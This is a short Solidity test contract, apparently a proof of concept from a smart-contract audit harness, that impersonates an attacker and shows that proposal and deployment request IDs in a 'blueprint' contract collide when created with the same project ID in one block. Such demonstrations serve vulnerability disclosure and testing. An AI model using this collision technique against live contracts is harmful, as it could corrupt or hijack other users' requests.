// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        bytes32 pid = keccak256("proj-collision");
        string memory b64 = "AAAA";
        string memory url = "https://example.com";

        vm.startPrank(attacker);
        bytes32 propReq = blueprint.createProjectIDAndProposalRequest(pid, b64, url);

        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)", pid, b64, url
            )
        );
        vm.stopPrank();

        assertTrue(ok, "deployment request should succeed in same block");
        bytes32 depReq = abi.decode(ret, (bytes32));
        assertEq(propReq, depReq, "proposal and deployment requestIDs should collide");
    }
}
